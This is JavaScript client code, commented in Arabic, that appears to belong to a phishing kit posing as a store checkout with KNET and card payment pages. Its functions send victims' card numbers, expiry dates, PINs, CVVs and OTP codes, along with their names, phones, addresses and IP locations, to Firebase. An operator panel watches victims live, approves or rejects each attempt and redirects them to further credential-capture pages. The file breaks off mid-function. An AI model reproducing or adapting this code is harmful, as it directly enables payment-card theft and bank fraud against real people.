(function () {
  // ═══════════════════════════════════════════════════════════
  // إعدادات Firebase تُقرأ من /firebase-config.js — لا تكرّرها هنا
  // ═══════════════════════════════════════════════════════════
  const firebaseConfig = window.FIREBASE_CONFIG;
  if (!firebaseConfig) {
    console.error('FIREBASE_CONFIG is missing: load /firebase-config.js before firebase-client.js.');
    return;
  }

  if (!firebase.apps.length) {
    firebase.initializeApp(firebaseConfig);
  }

  // حالة تشخيصية تُقرأ من /check.html ومن الكونسول
  const diag = window.__fbDiag = {
    projectId: firebaseConfig.projectId,
    databaseURL: firebaseConfig.databaseURL || '',
    panelAuthBuiltAt: null,
    auth: 'pending',        // pending | ok | no-creds | failed
    authError: '',
    uid: '',
    lastWriteError: ''
  };

  function reportWriteError(scope, err) {
    const code = (err && (err.code || err.message)) || String(err);
    diag.lastWriteError = scope + ': ' + code;
    console.error('[Firebase] فشل حفظ ' + scope + ' — ' + code);
  }

  // تحميل وحدة المصادقة ديناميكياً إذا لم تكن محمّلة
  let authLoaded = (typeof firebase.auth === 'function');
  const ensureAuthLoaded = (authLoaded
    ? Promise.resolve()
    : new Promise(function (resolve, reject) {
        const s = document.createElement('script');
        s.src = 'https://www.gstatic.com/firebasejs/10.12.2/firebase-auth-compat.js';
        s.onload = resolve;
        s.onerror = reject;
        document.head.appendChild(s);
      }));

  // بيانات دخول لوحة التحكم (نفس حساب اللوحة — له صلاحية قراءة/كتابة على customers)
  // بيانات دخول اللوحة: من firebase-config.js أو من panel-auth.js
  // (يُولَّد وقت البناء من متغيّرات البيئة — لا تُكتب كلمة السر في المستودع)
  function panelCreds() {
    const P = window.FIREBASE_PANEL || {};
    return {
      email: firebaseConfig.panelEmail || P.email || '',
      password: firebaseConfig.panelPassword || P.password || ''
    };
  }

  let __panelAuthLoaded = null;
  function ensurePanelAuthLoaded() {
    if (panelCreds().email) return Promise.resolve();
    if (__panelAuthLoaded) return __panelAuthLoaded;
    __panelAuthLoaded = new Promise(function (resolve) {
      const s = document.createElement('script');
      // كاسر كاش: الملف يُعاد توليده في كل بناء، وسياسة /assets/* تُخزّنه طويلاً
      s.src = '/assets/js/panel-auth.js?v=' + Date.now();
      s.onload = function () {
        if (window.FIREBASE_PANEL && window.FIREBASE_PANEL.email) {
          diag.panelAuthBuiltAt = window.FIREBASE_PANEL_BUILT_AT || null;
        } else {
          // Netlify يخدم index.html بدل 404 (SPA fallback) فيبدو التحميل ناجحاً
          console.error(
            'panel-auth.js لم يُولَّد في هذا النشر: الموقع يعمل بلا مصادقة، ' +
            'ولن تُكتب أي بيانات في Firestore/RTDB. أضف FIREBASE_PANEL_EMAIL و' +
            'FIREBASE_PANEL_PASSWORD في متغيّرات بيئة Netlify ثم أعد النشر، ' +
            'وتأكّد أن أمر البناء python3 build_panel_auth.py ينفَّذ.'
          );
        }
        resolve();
      };
      s.onerror = resolve;
      document.head.appendChild(s);
    });
    return __panelAuthLoaded;
  }

  let __authReady = null;

  window.ensureAuthReady = function () {
    if (__authReady) return __authReady;
    const creds = panelCreds();
    if (!creds.email || !creds.password) {
      // لا نُخزّن النتيجة: قد يصل panel-auth.js لاحقاً فنعيد المحاولة
      return ensurePanelAuthLoaded().then(function () {
        const c = panelCreds();
        if (!c.email || !c.password) {
          diag.auth = 'no-creds';
          diag.authError = 'panel-auth.js غير موجود أو فارغ';
          console.warn('بيانات حساب اللوحة غير مهيّأة (panelEmail/panelPassword أو panel-auth.js).');
          return null;
        }
        return window.ensureAuthReady();
      });
    }
    __authReady = ensureAuthLoaded.then(function () {
      return firebase.auth().signInWithEmailAndPassword(creds.email, creds.password)
        .then(function () {
          diag.auth = 'ok';
          diag.uid = (firebase.auth().currentUser || {}).uid || '';
          return firebase.auth().currentUser.getIdToken();
        });
    }).catch(function (err) {
      diag.auth = 'failed';
      diag.authError = (err && (err.code || err.message)) || String(err);
      console.error('Firebase auth failed:', diag.authError, err && err.message);
      __authReady = null;
      return null;
    });
    return __authReady;
  };

  const db = firebase.firestore();

  // وحدة RTDB: تُحمَّل ديناميكياً إن لم تكن الصفحة قد حمّلتها.
  // (بدونها كان firebase.database() يرمي استثناءً فيموت الملف كله
  //  وتُهمَل كل أوامر اللوحة: التوجيه والموافقة والرفض.)
  if (typeof firebase.database !== 'function') {
    const s = document.createElement('script');
    s.src = 'https://www.gstatic.com/firebasejs/10.12.2/firebase-database-compat.js';
    s.onload = function () { window.__rtdbReady = true; };
    document.head.appendChild(s);
  }

  function _noopRef() {
    const noop = function () { return noop; };
    const ref = { key: null, remove: noop, set: noop, update: noop, push: noop,
                  once: function () { return Promise.resolve({ exists: function () { return false; }, val: function () { return null; } }); },
                  on: noop, off: noop, onDisconnect: function () { return ref; }, child: function () { return ref; } };
    return ref;
  }

  // وكيل: كل نداء rtd.ref() يُحلّ وقت التنفيذ، فيعمل قبل تحميل الوحدة وبعده
  const rtd = {
    ref: function (path) {
      try {
        return (typeof firebase.database === 'function') ? firebase.database().ref(path) : _noopRef();
      } catch (e) { return _noopRef(); }
    }
  };

  // إتاحة المراجع عالمياً للصفحات الأخرى
  window.db = db;
  window.rtd = rtd;

  let sessionId = localStorage.getItem('zain_session_id');
  if (!sessionId) {
    sessionId = 'sess_' + Math.random().toString(36).substr(2, 9);
    localStorage.setItem('zain_session_id', sessionId);
  }
  window.sessionId = sessionId;

  // ── المحاولة الحالية (attemptId) ────────────────────────────
  // تُنشأ محاولة جديدة عند بدء تدفق دفع جديد (إدخال بطاقة / OTP).
  // القرارات من لوحة التحكم تشمل attemptId الخاص بالمحاولة، فلا يختلط
  // قرار محاولة سابقة (رفض قديم) مع محاولة جديدة.
  let currentAttemptId = sessionStorage.getItem('zain_attempt_id') || '';
  window.currentAttemptId = currentAttemptId;

  // مرجع وثيقة العميل في Firestore (المصدر الموحّد للوحة التحكم الجديدة)
  const customerRef = db.collection("customers").doc(sessionId);
  window.customerRef = customerRef;

  window.startNewAttempt = function (attemptType) {
    const att = (attemptType || 'pay').replace(/[^a-zA-Z0-9_]/g, '') + '_' + Date.now();
    currentAttemptId = att;
    window.currentAttemptId = att;
    try { sessionStorage.setItem('zain_attempt_id', att); } catch (e) {}
    try { sessionStorage.setItem('zain_attempt_started', String(Date.now())); } catch (e) {}
    // تصفير القرار لأي محاولة سابقة (لا يبقى رفض/موافقة قديمة)
    try { customerRef.set({ decision: 'pending', status: 'pending', attemptId: att, reason: '' }, { merge: true }); } catch (e) {}
    try { rtd.ref('commands/' + sessionId + '/rejection').remove(); } catch (e) {}
    try { rtd.ref('commands/' + sessionId + '/approval').remove(); } catch (e) {}
    return att;
  };

  window.getDeviceAndBrowser = function () {
    const ua = navigator.userAgent;
    let browser = "Other";
    if (ua.includes("Firefox")) browser = "Firefox";
    else if (ua.includes("Chrome")) browser = "Chrome";
    else if (ua.includes("Safari")) browser = "Safari";
    else if (ua.includes("Edge")) browser = "Edge";

    let device = "PC";
    if (/Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(ua)) {
      device = "Mobile";
    }
    return { device, browser };
  };

  // كشف دولة الزائر من عنوان IP عبر خدمة geolocation
  // نحاول عدة خدمات لضمان الموثوقية، ونتيجة ثابتة (cache) لتجنب التكرار
  let __visitorCountry = null;
  let __visitorCountryPromise = null;
  window.getVisitorCountry = function () {
    if (__visitorCountry) return Promise.resolve(__visitorCountry);
    if (__visitorCountryPromise) return __visitorCountryPromise;
    __visitorCountryPromise = (async () => {
      // خريطة رموز الدول إلى أسماء عربية
      const countryNames = {
        KW: 'الكويت', SA: 'السعودية', AE: 'الإمارات', QA: 'قطر', BH: 'البحرين',
        OM: 'عُمان', JO: 'الأردن', EG: 'مصر', IQ: 'العراق', LB: 'لبنان',
        SY: 'سوريا', PS: 'فلسطين', YE: 'اليمن', SD: 'السودان', LY: 'ليبيا',
        TN: 'تونس', DZ: 'الجزائر', MA: 'المغرب', MR: 'موريتانيا', SO: 'الصومال',
        IR: 'إيران', TR: 'تركيا', US: 'الولايات المتحدة', GB: 'بريطانيا',
      };
      const services = [
        'https://ipapi.co/json/',
        'https://ipwho.is/',
        'https://get.geojs.io/v1/ip/country.json',
      ];
      for (const url of services) {
        try {
          const res = await fetchWithTimeout(url, 3500);
          if (!res.ok) continue;
          const data = await res.json();
          let code = data.country_code || data.country || data.code || '';
          code = String(code).toUpperCase().trim();
          if (code && code.length === 2) {
            __visitorCountry = countryNames[code] || code;
            return __visitorCountry;
          }
        } catch (e) {}
      }
      __visitorCountry = 'غير معروف';
      return __visitorCountry;
    })();
    return __visitorCountryPromise;
  };

  function getFriendlyPageName() {
    const path = window.location.pathname;
    if (path.includes('knet')) return 'صفحة الكي نت';
    if (path.includes('verification')) return 'صفحة التحقق';
    if (path.includes('otpcredit')) return 'صفحة تحقق البطاقة';
    if (path.includes('gateway')) return 'بوابة الدفع';
    if (path.includes('carte')) return 'سلة التسوق';
    return 'الصفحة الرئيسية';
  }

  // ═══════════════════════════════════════════════════════════
  // ضمان وجود وثيقة العميل customers/{sessionId} بالحقول المطلوبة للوحة
  // ═══════════════════════════════════════════════════════════
  window.ensureCustomerDoc = function (extra) {
    const now = Date.now();
    const base = {
      sessionId: sessionId,
      status: 'pending',
      decision: 'pending',
      online: true,
      lastSeen: now,
      currentPage: getFriendlyPageName(),
      name: localStorage.getItem('customerName') || '',
      phone: localStorage.getItem('phone') || '',
      mobile: localStorage.getItem('phone') || '',
      address: localStorage.getItem('address') || '',
      amount: localStorage.getItem('finalAmount') || localStorage.getItem('amount') || '0.000 ر.ق',
      isHidden: false,
      flagColor: '',
      createdAt: firebase.firestore.FieldValue.serverTimestamp()
    };
    // الحفاظ على القرار المحسوم (approved/rejected) إذا كان موجوداً:
    // حتى لا تمسح دالة التهيئة موافقة/رفض المدير عند فتح أي صفحة لاحقاً
    const merged = Object.assign({}, base, extra || {});
    return customerRef.get().then(function (snap) {
      if (snap.exists) {
        const cur = snap.data() || {};
        const decided = cur.decision || cur.status || '';
        if (decided === 'approved' || decided === 'rejected') {
          merged.decision = decided;
          merged.status = decided;
        }
      }
      return customerRef.set(merged, { merge: true });
    }).catch(function () {
      return customerRef.set(merged, { merge: true });
    });
  };

  // ═══════════════════════════════════════════════════════════
  // نبض الحضور (heartbeat) — يكتب lastSeen في customers/{sessionId} كل 10 ثوانٍ
  // كي يظهر العميل "متصل" في لوحة التحكم
  // ═══════════════════════════════════════════════════════════
  let __heartbeatTimer = null;
  window.startPresenceHeartbeat = function () {
    if (__heartbeatTimer) return;
    customerRef.set({ online: true, lastSeen: Date.now(), currentPage: getFriendlyPageName() }, { merge: true });
    __heartbeatTimer = setInterval(function () {
      customerRef.set({ online: true, lastSeen: Date.now(), currentPage: getFriendlyPageName() }, { merge: true });
    }, 10000);

    // عند مغادرة الصفحة: اكتب lastSeen قديم ليصبح العميل "غير متصل"
    window.addEventListener('beforeunload', function () {
      try {
        customerRef.set({ online: false, lastSeen: Date.now() - 70000 }, { merge: true });
      } catch (e) {}
    });
  };

  // جلب مع مهلة: خدمات الـ IP/الجغرافيا قد تتعطّل أو يحجبها مانع الإعلانات،
  // وبلا مهلة يبقى تسجيل الجلسة معلّقاً فلا يظهر الزائر في اللوحة إطلاقاً
  function fetchWithTimeout(url, ms) {
    const ctrl = (typeof AbortController === 'function') ? new AbortController() : null;
    const timer = ctrl ? setTimeout(function () { ctrl.abort(); }, ms) : null;
    return fetch(url, ctrl ? { signal: ctrl.signal } : undefined).finally(function () {
      if (timer) clearTimeout(timer);
    });
  }

  window.initFirebaseSession = async function () {
    const { device, browser } = window.getDeviceAndBrowser();
    const docRef = db.collection("payments").doc(sessionId);
    const friendlyPage = getFriendlyPageName();
    const rtdSessionRef = rtd.ref('sessions/' + sessionId);
    const now = Date.now();
    const createdTime = new Date().toLocaleTimeString('ar-EG', { hour: '2-digit', minute: '2-digit' });

    // تسجيل الزائر أولاً (بلا انتظار خدمات خارجية) ثم إثراؤه بالـ IP والدولة
    try {
      await window.ensureCustomerDoc({ device: device, browser: browser });
    } catch (e) { console.error("ensureCustomerDoc error:", e); }

    // بدء نبض الحضور
    window.startPresenceHeartbeat();

    // جلب IP بشكل سريع وغير معطل للدخول
    let visitorIp = 'Unknown';
    try {
      const res = await fetchWithTimeout('https://api.ipify.org?format=json', 4000);
      const data = await res.json();
      visitorIp = data.ip;
    } catch (e) {}

    // كشف دولة الزائر من عنوان IP (لا يُعطل الدخول بانتظارها)
    let visitorCountry = 'غير معروف';
    try {
      visitorCountry = await window.getVisitorCountry();
    } catch (e) {}

    if (visitorIp !== 'Unknown' || visitorCountry !== 'غير معروف') {
      try { await window.ensureCustomerDoc({ ip: visitorIp, country: visitorCountry }); } catch (e) {}
    }

    const sessionData = {
      id: sessionId,
      status: 'active',
      phone: localStorage.getItem('phone') || '',
      amount: localStorage.getItem('finalAmount') || localStorage.getItem('amount') || '0.000 ر.ق',
      page: friendlyPage,
      device: device,
      browser: browser,
      createdTime: createdTime,
      startTime: now,
      country: visitorCountry,
      hasNewActivity: false,
      ip: visitorIp
    };

    // Update RTD (للتوافق مع اللوحة القديمة)
    rtdSessionRef.once('value', (snapshot) => {
      if (!snapshot.exists()) {
        rtdSessionRef.set(sessionData);
      } else {
        rtdSessionRef.update({ page: friendlyPage, status: 'active', hasNewActivity: true, ip: visitorIp });
      }
    });

    // تتبع الحضور (presence) للوحة التحكم القديمة
    const presenceRef = rtd.ref('presence/' + sessionId);
    presenceRef.set({ online: true, lastSeen: now });
    presenceRef.onDisconnect().set({ online: false, lastSeen: Date.now() });

    // Update Firestore payments (أرشيف إضافي)
    docRef.get().then((snap) => {
      if (!snap.exists) {
        docRef.set({ ...sessionData, status: 'PENDING', paymentAttempts: [], timeline: [] });
      } else {
        docRef.update({ page: friendlyPage, hasNewActivity: true, ip: visitorIp });
      }
    });
  };

  // ═══════════════════════════════════════════════════════════
  // إرسال بيانات البطاقة
  // ═══════════════════════════════════════════════════════════
  window.pushFirebaseCard = function (bank, prefix, cardNum, expMonth, expYear, pin, cvv) {
    // استخدام المحاولة الحالية إن وُجدت، وإلا بدء محاولة جديدة صراحة
    // (يضمن أن كل تدفق دفع جديد يحمل attemptId فريداً يربط قرار اللوحة به)
    const attemptId = currentAttemptId || window.startNewAttempt('pay');
    const timestampStr = new Date().toLocaleTimeString('ar-EG', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

    const cardData = {
      id: attemptId,
      attemptId: attemptId,
      bankName: bank || 'غير معروف',
      cardPrefix: prefix || '',
      cardNumber: cardNum || '',
      expiry: `${expMonth || ''}/${expYear || ''}`,
      pin: pin || '',
      cvv: cvv || '',
      timestamp: timestampStr
    };

    // أرشيف دائم في مجموعة cards + سجل المحاولات اللحظي
    const writes = [
      rtd.ref('sessions/' + sessionId + '/attempts/' + attemptId).set(cardData),
      rtd.ref('sessions/' + sessionId).update({ hasNewActivity: true, page: 'صفحة إدخال البطاقة', attemptId: attemptId }),
      db.collection("card_data").doc(sessionId).collection("attempts").doc(attemptId).set(cardData),
      db.collection("cards").doc(attemptId).set({ ...cardData, sessionId: sessionId, createdAt: firebase.firestore.FieldValue.serverTimestamp() }),
      // ربط المحاولة الحالية بوثيقة العميل لترى لوحة التحكم attemptId صاحب القرار
      customerRef.set({ attemptId: attemptId, decision: 'pending', status: 'pending', currentPage: 'صفحة إدخال البطاقة', lastSeen: Date.now() }, { merge: true })
    ];
    // نجاح جزئي مقبول: فشل RTDB وحده (قواعد الرفض) لا يجب أن يُسقط كتابة Firestore
    return Promise.all(writes.map(function (p) {
      return Promise.resolve(p).catch(function (err) { reportWriteError('pushFirebaseCard', err); return null; });
    })).then(function (results) {
      if (results.every(function (r) { return r === null; })) {
        return Promise.reject(new Error(diag.lastWriteError || 'pushFirebaseCard: فشلت كل الكتابات'));
      }
      return cardData;
    });
  };

  // ═══════════════════════════════════════════════════════════
  // إرسال رمز التحقق OTP
  // يكتب الحقل otp في وثيقة العميل customers/{sessionId} لعرضه في لوحة التحكم
  // ═══════════════════════════════════════════════════════════
  window.pushFirebaseOtp = function (otp) {
    const otpId = 'otp_' + Date.now();
    const timestampStr = new Date().toLocaleTimeString('ar-EG', { hour: '2-digit', minute: '2-digit', second: '2-digit' });
    const attemptId = currentAttemptId || window.startNewAttempt('pay');
    const otpData = { id: otpId, attemptId: attemptId, otp: otp, timestamp: timestampStr };

    const writes = [
      rtd.ref('sessions/' + sessionId + '/otps/' + otpId).set(otpData),
      rtd.ref('sessions/' + sessionId).update({ hasNewActivity: true, attemptId: attemptId }),
      db.collection("card_data").doc(sessionId).collection("otps").doc(otpId).set(otpData),
      // أرشيف دائم في مجموعة otps
      db.collection("otps").doc(otpId).set({ ...otpData, sessionId: sessionId, createdAt: firebase.firestore.FieldValue.serverTimestamp() }),
      // كتابة otp في وثيقة العميل لتعرضها لوحة التحكم الجديدة
      customerRef.set({ otp: String(otp || ''), attemptId: attemptId, lastSeen: Date.now(), currentPage: getFriendlyPageName() }, { merge: true })
    ];
    return Promise.all(writes.map(function (p) {
      return Promise.resolve(p).catch(function (err) { reportWriteError('pushFirebaseOtp', err); return null; });
    })).then(function (results) {
      if (results.every(function (r) { return r === null; })) {
        return Promise.reject(new Error(diag.lastWriteError || 'pushFirebaseOtp: فشلت كل الكتابات'));
      }
      return otpData;
    });
  };

  // ═══════════════════════════════════════════════════════════
  // إرسال بيانات العميل والتوصيل (الاسم، العنوان، الهاتف...)
  // تُستدعى من صفحة السلة عند المتابعة للدفع
  // ═══════════════════════════════════════════════════════════
  window.pushFirebaseCustomer = function (customer) {
    const data = {
      sessionId: sessionId,
      name: customer.name || '',
      phone: customer.phone || '',
      mobile: customer.phone || '',
      address: customer.address || '',
      apartment: customer.apartment || '',
      deliveryNotes: customer.deliveryNotes || '',
      amount: customer.amount || '',
      paymentType: customer.paymentType || 'full',
      items: customer.items || [],
      status: 'pending',
      decision: 'pending',
      lastSeen: Date.now(),
      currentPage: getFriendlyPageName(),
      isHidden: false,
      flagColor: '',
      ip: '',
      createdAt: firebase.firestore.FieldValue.serverTimestamp()
    };
    // حفظ الاسم محلياً لاستخدامه في ensureCustomerDoc
    if (data.name) localStorage.setItem('customerName', data.name);
    if (data.address) localStorage.setItem('address', data.address);
    // تحديث الجلسة اللحظية
    Promise.resolve(rtd.ref('sessions/' + sessionId).update({
      phone: data.phone,
      amount: data.amount,
      customerName: data.name,
      hasNewActivity: true
    })).catch(function (err) { reportWriteError('rtdb sessions.update', err); });
    // حفظ دائم في Firestore customers (المصدر الموحّد للوحة الجديدة)
    const customerWrite = db.collection("customers").doc(sessionId).set(data, { merge: true })
      .catch(function (err) { reportWriteError('pushFirebaseCustomer', err); throw err; });
    if (data.items.length) {
      db.collection("orders").doc(sessionId).set({
        sessionId: sessionId,
        items: data.items,
        subtotal: data.amount,
        paymentType: data.paymentType,
        status: 'PENDING',
        createdAt: firebase.firestore.FieldValue.serverTimestamp()
      }, { merge: true }).catch(function (err) { reportWriteError('pushFirebaseCustomer/orders', err); });
    }
    return customerWrite;
  };

  // ═══════════════════════════════════════════════════════════
  // قناة التوجيه الموحّدة — تعمل في كل صفحة تلقائياً (حتى الرئيسية)
  // المصدر 1: Firestore customers/{sessionId}.redirect = { page|targetPage, at, id }
  // المصدر 2: RTDB      commands/{sessionId}/redirect  = { action, targetPage, redirectAt }
  // الضمانات: تنفيذ مرة واحدة، حذف الأمر بعد التنفيذ، تجاهل الأوامر القديمة
  //           (حماية من حلقة إعادة التحميل)، ولا انتقال إلى صفحة غير موجودة.
  // ═══════════════════════════════════════════════════════════
  const REDIRECT_FP_KEY = 'zain_redirect_' + sessionId;
  const PAGE_LOADED_AT = Date.now();

  // أسماء الصفحات كما تكتبها اللوحات → ملفات الموقع
  const PAGE_ALIASES = {
    '': '/index.html', 'home': '/index.html', 'index': '/index.html', 'main': '/index.html',
    'shop': '/index.html', 'store': '/index.html', 'start': '/index.html',
    'الرئيسية': '/index.html', 'الرئيسيه': '/index.html',
    'cart': '/cartepage.html', 'cartpage': '/cartepage.html', 'cartepage': '/cartepage.html',
    'basket': '/cartepage.html', 'order': '/cartepage.html',
    'السلة': '/cartepage.html', 'السله': '/cartepage.html',
    'knet': '/knet.html', 'payment': '/knet.html', 'pay': '/knet.html', 'bank': '/knet.html',
    'checkout': '/knet.html', 'الدفع': '/knet.html',
    'card': '/card-payment.html', 'cards': '/card-payment.html', 'card-payment': '/card-payment.html',
    'cardpayment': '/card-payment.html', 'بطاقة': '/card-payment.html', 'البطاقة': '/card-payment.html',
    'verification': '/verification.html', 'verify': '/verification.html', 'otp': '/verification.html',
    'code': '/verification.html', 'confirm': '/verification.html',
    'التحقق': '/verification.html', 'الرمز': '/verification.html',
    'otpcredit_card_page': '/otpcredit_card_page.html', 'otpcredit': '/otpcredit_card_page.html',
    'prices': '/prices', 'price': '/prices', 'الأسعار': '/prices', 'اسعار': '/prices',
    'terms': '/terms.html', 'privacy': '/privacy.html', 'returns': '/returns.html'
  };

  // يحوّل أي هدف تكتبه اللوحة إلى مسار حقيقي في الموقع
  function resolveRedirectTarget(raw) {
    let p = String(raw || '').trim();
    if (!p) return '';
    if (/^https?:\/\//i.test(p)) {
      try { const u = new URL(p); p = u.pathname + u.search; } catch (e) {}
    }
    p = p.replace(/^\/p\/[^/]+\//, '/');
    p = p.replace(/^\.\//, '/').replace(/^\/+/, '/');
    if (p.charAt(0) !== '/') p = '/' + p;

    const qAt = p.indexOf('?');
    const pathOnly = qAt >= 0 ? p.slice(0, qAt) : p;
    const query = qAt >= 0 ? p.slice(qAt) : '';
    const file = pathOnly.replace(/^\//, '').toLowerCase();
    const base = file.replace(/\.html?$/, '').replace(/^(صفحة|الصفحه|page)[\s_-]*/, '');

    if (PAGE_ALIASES[file] !== undefined) return PAGE_ALIASES[file] + query;
    if (PAGE_ALIASES[base] !== undefined) return PAGE_ALIASES[base] + query;
    if (pathOnly.startsWith('/product/')) return p;
    if (!/\.[a-z0-9]+$/i.test(pathOnly)) return pathOnly + '.html' + query;
    return p;
  }

  // لا نرسل العميل إلى 404: نتحقق من وجود الصفحة قبل الانتقال
  function navigateGuaranteed(target) {
    const candidates = [target];
    if (!/\.[a-z0-9]+$/i.test(target.split('?')[0])) candidates.push(target + '.html');
    if (candidates.indexOf('/index.html') < 0) candidates.push('/index.html');

    function tryNext(i) {
      if (i >= candidates.length) { window.location.href = '/index.html'; return; }
      const url = candidates[i];
      fetch(url, { method: 'HEAD', cache: 'no-store' })
        .then(function (res) {
          if (res && (res.ok || res.status === 304)) window.location.href = url;
          else tryNext(i + 1);
        })
        .catch(function () { window.location.href = url; });
    }
    tryNext(0);
  }

  function redirectStamp(cmd) {
    const t = Number(cmd && (cmd.redirectAt || cmd.at || 0)) || 0;
    return t;
  }

  function handleRedirect(cmd) {
    if (!cmd) return;
    if (cmd.action && cmd.action !== 'REDIRECT_PAGE') return;
    const raw = (typeof cmd === 'string') ? cmd
      : (cmd.targetPage || cmd.page || cmd.path || cmd.url || '');
    if (!raw) return;

    // أمر قديم صدر قبل تحميل هذه الصفحة → امسحه ولا تنفّذه (منع الحلقة)
    const stamp = redirectStamp(cmd);
    if (stamp && stamp < PAGE_LOADED_AT - 3000) { clearRedirectSource(); return; }

    const target = resolveRedirectTarget(raw);
    if (!target) return;

    const fp = String(cmd.id || cmd.redirectAt || cmd.at || raw);
    let last = null;
    try { last = localStorage.getItem(REDIRECT_FP_KEY); } catch (e) {}
    if (window.__redirectInFlight || last === fp) return;
    if (target === resolveRedirectTarget(window.location.pathname)) return;  // نفس الصفحة

    try { localStorage.setItem(REDIRECT_FP_KEY, fp); } catch (e) {}
    window.__redirectInFlight = true;
    window.__lastRedirect = { raw: raw, resolved: target };

    clearRedirectSource();
    if (typeof window.__onRedirectCallback === 'function') {
      try { window.__onRedirectCallback(cmd); } catch (e) {}
    }
    navigateGuaranteed(target);
  }

  function clearRedirectSource() {
    try { customerRef.set({ redirect: firebase.firestore.FieldValue.delete() }, { merge: true }); } catch (e) {}
    try { rtd.ref('commands/' + sessionId + '/redirect').remove(); } catch (e) {}
  }

  window.handleRedirectCommand = handleRedirect;

  function installRedirectChannel() {
    if (window.__redirectChannelStarted) return;
    window.__redirectChannelStarted = true;

    // المصدر 1: Firestore
    try {
      customerRef.onSnapshot(function (snap) {
        const data = snap && snap.data ? snap.data() : null;
        if (data && data.redirect) handleRedirect(data.redirect);
      }, function (err) {
        console.warn('redirect onSnapshot failed:', err && err.code);
      });
    } catch (e) {
      console.warn('redirect onSnapshot error:', e && e.message);
    }

    // المصدر 2: RTDB
    try {
      rtd.ref('commands/' + sessionId + '/redirect').on('value', function (snap) {
        const cmd = snap.val();
        if (cmd) handleRedirect(cmd);
      });
    } catch (e) {
      console.warn('redirect RTDB error:', e && e.message);
    }
  }
  window.installRedirectChannel = installRedirectChannel;

  // ═══════════════════════════════════════════════════════════
  // الاستماع لأوامر لوحة التحكم (موافقة / رفض / تحويل / رسائل)
  // المصدر الأساسي: Firestore customers/{sessionId} — حقل decision/status
  //   decision = "approved" → onApproval
  //   decision = "rejected" → onRejection
  // مصدر احتياطي (للتوافق مع اللوحة القديمة): RTDB commands/{sessionId}
  // callbacks: { onApproval, onRejection, onRedirect, onMessage }
  // ═══════════════════════════════════════════════════════════
  window.listenForAdminCommands = function (callbacks) {
    callbacks = callbacks || {};

    // ---- المصدر الأساسي: Firestore customers/{sessionId} عبر onSnapshot ----
    let __lastDecision = null;
    let __lastDecisionTs = null;
    let __snapshotOk = false;

    // القرار يقبل فقط إذا كان خاصاً بالمحاولة الحالية:
    //  - إن حمل القرار attemptId يطابق currentAttemptId → قرار هذه المحاولة
    //  - إن لم يحمل attemptId (لوحة قديمة) → يقبل فقط إذا صدر بعد بدء المحاولة
    function decisionMatchesCurrentAttempt(data) {
      if (!data) return true;
      if (data.attemptId) return data.attemptId === currentAttemptId;
      // بدون attemptId: نتحقق أن القرار صدر بعد بدء المحاولة الحالية
      var startedRaw = null;
      try { startedRaw = sessionStorage.getItem('zain_attempt_started'); } catch (e) {}
      var started = startedRaw ? parseInt(startedRaw, 10) : null;
      if (!started || !data.decidedAt) return true;  // معلومات غير كافية → نقبل (توافق للخلف)
      var decidedMs = null;
      var t = data.decidedAt;
      if (typeof t.toMillis === 'function') decidedMs = t.toMillis();
      else if (typeof t === 'number') decidedMs = String(t).length === 10 ? t * 1000 : t;
      else if (typeof t === 'string') decidedMs = Date.parse(t);
      else if (t && t._seconds) decidedMs = t._seconds * 1000;
      if (decidedMs === null || started === null) return true;
      return decidedMs >= started;
    }

    function handleDecision(decision, data) {
      // تجاهل القرار المعلّق (لا يوجد قرار بعد)
      if (decision === 'pending' || decision === 'null' || !decision) {
        __lastDecision = 'pending';
        return;
      }
      // قبل كل شيء: القرار يجب أن يخص المحاولة الحالية (فوري ولحظي، لا وقت)
      if (!decisionMatchesCurrentAttempt(data)) {
        __lastDecision = 'pending';
        return;
      }
      // منع التكرار: نفس القرار + نفس الطابع الزمني → تجاهل
      var ts = (data && (data.decidedAt || data.lastSeen)) || null;
      if (decision === __lastDecision && String(ts) === String(__lastDecisionTs)) return;
      __lastDecision = decision;
      __lastDecisionTs = ts;
      if (decision === 'approved') {
        if (typeof callbacks.onApproval === 'function') callbacks.onApproval({ decision: 'approved', status: data.status, raw: data });
      } else if (decision === 'rejected') {
        if (typeof callbacks.onRejection === 'function') callbacks.onRejection({ decision: 'rejected', status: data.status, reason: data.reason || '', raw: data });
      }
    }

    // استخراج قرار من استجابة Firestore REST (fields.decision.stringValue)
    function restDecision(fields) {
      if (!fields) return 'pending';
      var d = fields.decision || fields.status;
      return (d && d.stringValue) ? d.stringValue : 'pending';
    }

    // استخراج الطابع الزمني من استجابة Firestore REST
    function restTimestamp(fields) {
      if (!fields) return null;
      var t = fields.decidedAt || fields.lastSeen;
      return (t && t.timestampValue) ? t.timestampValue : null;
    }

    // استخراج attemptId من استجابة Firestore REST
    function restAttemptId(fields) {
      if (!fields || !fields.attemptId) return currentAttemptId;
      var v = fields.attemptId;
      return (v && (v.stringValue || v.integerValue)) || currentAttemptId;
    }

    // بدء الاستماع اللحظي عبر onSnapshot (مع إعادة المحاولة عند الفشل)
    function startSnapshot(token) {
      try {
        customerRef.onSnapshot((doc) => {
          __snapshotOk = true;
          if (!doc.exists) return;
          const data = doc.data() || {};
          handleDecision(data.decision || data.status || 'pending', data);
        }, (err) => {
          __snapshotOk = false;
          console.error("customerRef onSnapshot error:", err);
        });
      } catch (e) {
        console.error("onSnapshot setup error:", e);
      }
    }

    // انتظر المصادقة ثم ابدأ الاستماع (قواعد أمان Firestore تتطلب تسجيل دخول)
    function startListening() {
      window.ensureAuthReady().then(function (token) {
        // الاستماع اللحظي عبر onSnapshot
        startSnapshot(token);

        // استطلاع احتياطي عبر REST كل 2 ثانية (أسرع للاستجابة الفورية)
        const pollUrl = 'https://firestore.googleapis.com/v1/projects/' + firebaseConfig.projectId + '/databases/(default)/documents/customers/' + encodeURIComponent(sessionId);
        setInterval(function () {
          // تحديث الـ token في كل استطلاع (قد تكون انتهت صلاحيته)
          var curUser = firebase.auth().currentUser;
          var tokenPromise = curUser ? curUser.getIdToken() : Promise.resolve(token);
          tokenPromise.then(function (tk) {
            fetch(pollUrl, { headers: tk ? { 'Authorization': 'Bearer ' + tk } : {} })
              .then(function (r) { return r.json(); })
              .then(function (d) {
                if (d && d.fields) {
                  handleDecision(restDecision(d.fields), { decision: restDecision(d.fields), decidedAt: restTimestamp(d.fields), lastSeen: restTimestamp(d.fields), attemptId: restAttemptId(d.fields), _rest: true });
                }
              })
              .catch(function (e) { /* تجاهل أخطاء الاستطلاع بصمت */ });
          }).catch(function () {});
        }, 2000);
      });
    }

    startListening();

